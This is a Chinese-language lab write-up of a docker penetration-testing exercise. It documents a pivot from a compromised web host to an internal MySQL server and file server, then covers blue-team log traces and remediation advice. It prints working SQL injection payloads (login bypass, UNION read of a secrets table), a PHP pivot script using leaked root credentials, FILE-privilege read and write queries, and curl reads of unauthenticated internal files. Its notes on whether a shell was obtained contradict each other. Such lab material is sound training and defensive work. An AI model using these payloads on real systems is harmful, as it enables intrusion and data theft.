# 第三步：横向移动——用泄露的数据库口令，从 web 跳进内网

日期：2026-12-13

## 这一步要证明什么

一句话：外网攻击者拿到 web 的注入点之后，能读到内网数据库里的**全部**数据，
而攻击机自己根本碰不到数据库——必须借道 web。

## 攻击链现在是真实的，不再是模拟

最早写这份文档时，web 上没有命令执行漏洞，所以横向移动是用
`docker exec -i lab-web php < 脚本` 来模拟"攻击者已经能在 web 上执行命令"。

后来补了 `tools.php`（网络诊断页）的命令注入，这一环就补上了：
**登录页注入绕过 → 命令注入拿到 www-data → 从攻击机下载脚本执行 → 连内网数据库**，
整条链全部通过 HTTP 完成，不需要 `docker exec`。细节见 `docs/step2c-tools.md`。

下面"实测过程"里的命令还是用 `docker exec` 的形式写，那是为了单独验证某一步、方便复现；
完整链路的走法在 `step2c-tools.md` 里。口令、网络连通性、数据库权限、读写文件的能力都是真实测出来的。

## 攻击链

```
攻击机 10.10.10.10
  │ 1. 登录页注入绕过，冒充 admin
  │ 2. 订单查询页 UNION 注入，读出 secrets 表里的数据库口令 labroot
  ▼
web 10.10.10.20 / 10.10.20.20（唯一双网卡机器）
  │ 3. 用 labroot 连 10.10.20.50:3306
  ▼
db 10.10.20.50
    4. 读到全部用户口令、订单、机密
    5. 账号是 root@%，权限全开
    6. 能往数据库服务器磁盘写文件
```

## 用到的脚本

都放在项目的 `scripts/` 目录里，可以直接重跑：

| 文件 | 作用 |
|---|---|
| `step3-attacker.sh` | 在攻击机里重放两条注入，冒充 admin 并读出 secrets |
| `step3-pivot.php` | 在 web 容器里用泄露口令连内网库，列出库、表、数据、权限、日志开关 |
| `step3-trace.php` | 查数据库侧的连接统计（蓝队视角） |
| `step3-file.php` | 试着用 FILE 权限读数据库服务器上的文件 |
| `step3-write.php` | 往 `/var/lib/mysql-files/` 写一个文件再读回来 |

## 实测过程

### 1. 攻击机重放注入，拿到数据库口令

```bash
docker exec -i lab-attacker sh -s < /root/lab/scripts/step3-attacker.sh
```

脚本里就是第二步验证过的两条注入（curl 发的）：

```bash
T=http://10.10.10.20
curl -s -c /tmp/j.jar -o /dev/null --data-urlencode "username=admin' -- " -d "password=x" $T/login.php
curl -s -b /tmp/j.jar -G --data-urlencode "q=' UNION SELECT 1,1,note,0 FROM secrets -- " $T/search.php
```

输出：

```
  登录绕过后的身份：admin
  用 UNION 读 secrets 表，表格里显示：
1|2|办公电脑|5999.00|2|3|显示器|1299.00|1|1|实验用机密：数据库管理员口令为 labroot|0.00|
```

最后那一段 `实验用机密：数据库管理员口令为 labroot` 就是 secrets 表的内容——数据库口令到手。

### 2. web 的网络身份（为什么它是跳板）

```bash
docker exec lab-web sh -c "hostname; hostname -I"
```

```
web
10.10.10.20 10.10.20.20
```

两张网卡：一张在 dmz（对外），一张在内网。六台机器里只有它同时接两张网，
所以它是攻击者从外网进内网的**唯一**通道。

### 3. 从 web 用泄露的口令连内网数据库

```bash
docker exec -i lab-web php < /root/lab/scripts/step3-pivot.php
```

脚本核心（连接部分）：

```php
$pdo = new PDO("mysql:host=10.10.20.50;port=3306;charset=utf8mb4", "root", "labroot", [
    PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
]);
```

输出（节选）：

```
连接成功：mysql:host=10.10.20.50;port=3306;charset=utf8mb4  账号 root / 口令 labroot
发起连接的容器：web（10.10.10.20）

--- 当前身份 ---
db_user=root@10.10.20.20  db_host=db  port=3306  version=8.0.46

--- 所有数据库 ---
Database=corp
Database=information_schema
Database=mysql
Database=performance_schema
Database=sys
```

`db_user=root@10.10.20.20` 说明：数据库看到的来源是 web 的内网网卡，
和攻击机的 10.10.10.10 没有关系——在数据库看来，这就是"自己人"在访问。

### 4. 拿到了什么

| 库 | 表 | 内容 |
|---|---|---|
| corp | users | 3 个用户，口令**明文**：`admin/admin123`、`zhangsan/pass123`、`lisi/pass456` |
| corp | secrets | `实验用机密：数据库管理员口令为 labroot` |
| corp | orders | 2 条订单：办公电脑 5999.00（zhangsan）、显示器 1299.00（lisi） |

注意 users 表：口令是明文存的。拿到这张表，攻击者就能拿去试别的系统（口令复用）。

### 5. 权限有多大

```sql
SHOW GRANTS;
```

```
GRANT SELECT, INSERT, UPDATE, DELETE, CREATE, DROP, RELOAD, SHUTDOWN, PROCESS, FILE, ...
  ON *.* TO `root`@`%` WITH GRANT OPTION
```

几个关键点，用大白话讲：

- `root@'%'`：`%` 表示**任何来源**都能用 root 连。不是只允许 web，是谁都行。
- `WITH GRANT OPTION`：还能把自己的权限分给别人。
- `CREATE USER`：可以新建账号——留一个只有攻击者知道的后门账号。
- `SHUTDOWN`：可以直接把数据库关掉。
- `FILE`：能读写数据库服务器上的文件（见下一节）。

再看数据库里到底有哪些账号：

```sql
SELECT user, host FROM mysql.user;
```

```
user=root  host=%
user=root  host=localhost
（另外三个 mysql.* 是 MySQL 自带的系统账号）
```

业务账号只有 root。**没有任何"最小权限"账号**——这套系统从设计上就没做权限分离。

### 6. FILE 权限实测：能不能读写数据库服务器的磁盘

先看限制：

```sql
SELECT @@secure_file_priv, @@datadir;
```

```
secure_file_priv=/var/lib/mysql-files/  datadir=/var/lib/mysql/
```

`secure_file_priv` 规定 FILE 权限只能碰 `/var/lib/mysql-files/` 这个目录。
所以读系统文件会失败：

```sql
SELECT LOAD_FILE('/etc/passwd');
```

```
passwd=NULL
```

但在这个目录里，写和读都成功：

```sql
SELECT 'lab-write-proof' INTO OUTFILE '/var/lib/mysql-files/lab-proof.txt';
SELECT LOAD_FILE('/var/lib/mysql-files/lab-proof.txt');
```

```
content=lab-write-proof
```

到 db 容器里确认文件真的落盘了：

```bash
docker exec lab-db ls -l /var/lib/mysql-files/
docker exec lab-db cat /var/lib/mysql-files/lab-proof.txt
```

```
-rw-r----- 1 mysql mysql 16 Dec 13 07:28 lab-proof.txt
lab-write-proof
```

**这说明什么**：root 账号能在数据库服务器上落文件。真实环境里如果 `secure_file_priv`
是空的、或者指向 web 目录，就等于能直接写 webshell。这次是 MySQL 8 的默认配置
挡住了——正好是一个"默认配置挡住了什么、没挡住什么"的例子。

（`lab-proof.txt` 我留在 db 容器里当证据，想清掉就 `docker exec lab-db rm /var/lib/mysql-files/lab-proof.txt`。）

### 7. 对照：攻击机能不能直接连数据库

```bash
docker exec lab-attacker sh -c 'if nc -z -w 2 10.10.20.50 3306 2>/dev/null; then echo "  可连（不符合隔离设计）"; else echo "  不可连（隔离生效，必须借道 web）"; fi'
```

```
不可连（隔离生效，必须借道 web）
```

内网网段是 `internal: true`，攻击机没有到 10.10.20.0/24 的路由。
**这正是这套环境想验证的事**：网络隔离挡住了直连，但没挡住"先拿下边界机器再跳进去"。

## 蓝队视角：这次横向移动留下了什么痕迹

### web 侧：访问日志里有完整的 payload

```bash
docker logs lab-web 2>&1 | grep 10.10.10.10 | tail -3
```

```
10.10.10.10 - - [13/Dec/2026:07:28:10 +0000] "POST /login.php HTTP/1.1" 302 372 "-" "curl/8.14.1"
10.10.10.10 - - [13/Dec/2026:07:28:10 +0000] "GET /index.php HTTP/1.1" 200 1032 "-" "curl/8.14.1"
10.10.10.10 - - [13/Dec/2026:07:28:10 +0000] "GET /search.php?q=%27+UNION+SELECT+1%2c1%2cnote%2c0+FROM+secrets+--+ HTTP/1.1" 200 1800 "-" "curl/8.14.1"
```

第三条里的 `UNION SELECT ... FROM secrets` 就是注入 payload，URL 编码后原样留在日志里。
这是**最可靠的一条线索**。

### 数据库侧：默认几乎什么都不记

```sql
SELECT @@general_log, @@general_log_file, @@log_error;
```

```
general_log=0  general_log_file=/var/lib/mysql/db.log  log_error=stderr
```

- `general_log=0`：一般查询日志**关着**。攻击者查了哪些表、读了多少行，数据库默认不知道。
- `log_error=stderr`：错误日志只有启动、关闭、报错。`docker logs lab-db` 里翻不到任何
  关于这次连接的内容——成功登录默认不记。

唯一留下的是连接统计：

```sql
SELECT HOST, CURRENT_CONNECTIONS, TOTAL_CONNECTIONS FROM performance_schema.hosts;
```

```
HOST=10.10.20.20  CURRENT_CONNECTIONS=1  TOTAL_CONNECTIONS=46
```

但这条**区分不出攻击和正常业务**：web 上的业务代码本身就是用 root 从 10.10.20.20 连库的。
攻击者的连接和业务连接在数据库看来一模一样。

### 结论

只靠默认日志，横向移动这一段几乎是隐形的。蓝队能抓到的只有两处：

1. web 的访问日志里有注入 payload；
2. db 服务器磁盘上多了 `lab-proof.txt`（而且前提是有人去看）。

这就是第四步要做的事：把日志集中收起来，从 web 的访问记录把整条攻击链复盘出来。

## 补测：内网其他机器（app / files）

第三步一开始只验证了数据库。补测另外两台，结论是：**内网机器之间基本互信，
web 一旦被拿下，文件服务器上的机密文件可以直接读走，不需要任何认证。**

### 从 web 访问内部应用服务器（10.10.20.30:8000）

```bash
docker exec lab-web sh -c 'curl -s -m 5 -o /dev/null -w "HTTP %{http_code}\n" http://10.10.20.30:8000/'
```

```
HTTP 200
```

### 从 web 读文件服务器上的机密文件（10.10.20.40）

目录列表是 403（nginx 没开 autoindex），但**具体文件直接 200**，不需要登录：

```bash
# 文件名是中文，先编码成 %E5%91%98%E5%B7%A5...
docker exec lab-web sh -c "curl -s -m 5 'http://10.10.20.40/%E5%91%98%E5%B7%A5%E8%96%AA%E9%85%AC%E8%A1%A8.csv'"
```

```
工号,姓名,部门,月薪
1001,张三,财务部,18500
1002,李四,研发部,21000
1003,王五,研发部,19800
```

```bash
docker exec lab-web sh -c "curl -s -m 5 'http://10.10.20.40/%E5%B9%B6%E8%B4%AD%E6%96%B9%E6%A1%88.txt'"
```

```
【机密】2027 年并购方案（实验用虚构数据）
目标公司：示例科技有限公司
预算区间：1.2 亿 - 1.5 亿
```

### 对照：攻击机还是碰不到这两台

```
docker exec lab-attacker sh -c 'for ip in 10.10.20.40 10.10.20.30; do ... nc -z ...; done'
  10.10.20.40 不可连（隔离生效）
  10.10.20.30 不可连（隔离生效）
```

### 修复版对照：给文件服务器加认证

原来的 files 只靠"内网可信"，什么都没配。现在做了一个加认证的对照容器 `lab-files-fixed`（10.10.20.41），
同样的目录、同样的文件，只是 nginx 前面多了 basic auth：

```nginx
auth_basic "机密文件，需要登录";
auth_basic_user_file /etc/nginx/.htpasswd;
```

实测三组对比：

| 请求 | 漏洞版 10.10.20.40 | 修复版 10.10.20.41 |
|---|---|---|
| 不带账号读 `员工薪酬表.csv` | 200，112 字节（内容直接拿到） | **401** |
| 带正确账号 `labuser:labpass123` | 200 | 200，112 字节 |
| 密码错 | 200 | **401** |

```
漏洞版   HTTP 200  大小 112 字节
修复版   HTTP 401  大小 180 字节
带账号   HTTP 200  大小 112 字节
工号,姓名,部门,月薪
1001,张三,财务部,18500
...
密码错   HTTP 401
```

### 结论

- 内网里"连得上"基本等于"读得到"。漏洞版 files 只靠"内网可信"这一层，没有任何认证。
- 修复方向：files 加认证，并把 web → files 的网络策略收紧到只放行必要路径；
  或者干脆把机密文件移出 web 可达的范围。
- 这两台机器的访问日志也没有集中到日志中心，第四步"日志看不见横向移动"的结论对它们同样成立。

## 这次演练暴露的问题（修复建议）

| # | 问题 | 建议 |
|---|---|---|
| 1 | 业务用 root 连库 | 建最小权限账号，只给 corp 库的 SELECT/INSERT/UPDATE/DELETE |
| 2 | `root@'%'` 允许任意来源 | root 只留 `localhost`；业务账号只允许 `10.10.20.20` |
| 3 | 用户口令明文存 | 用 `password_hash()`（bcrypt）存哈希 |
| 4 | 机密和业务数据同库同权限 | 拆库、单独账号，机密不进业务库 |
| 5 | web 能直连 db 的全部端口 | 网络策略只放行 web → db 的 3306 |
| 6 | `general_log` 关着 | 开启查询日志或用审计插件，至少记录连接来源和账号 |
| 7 | 数据库口令写在 secrets 表里 | 密钥不该放数据库表里，应该放密钥管理系统 |

## 踩的坑

1. **`access.log` 是指向 `/dev/stdout` 的符号链接**。官方 php 镜像把 Apache 日志接到了
   容器标准输出，所以 `docker exec lab-web tail /var/log/apache2/access.log` 会一直阻塞
   （我第一次跑这条命令，200 秒后整条超时）。正确做法是 `docker logs lab-web`。
2. **`information_schema.tables` 的 `table_rows` 是估算值**。它给 secrets 表报 0 行，
   实际有 1 行。判断"有没有数据"要用 `SELECT COUNT(*)`，别信这个字段。
3. **`LOAD_FILE()` 返回 NULL 不一定是没权限**，先看 `@@secure_file_priv`。

## 还没做的

- 没有真的在 web 上拿 shell（本步用 `docker exec` 模拟，理由见"前提假设"）。
- ~~没验证 app（10.10.20.30）和 files（10.10.20.40）~~ → 已补测，见上文"补测：内网其他机器"。
- 第四步：从日志复盘这次攻击。
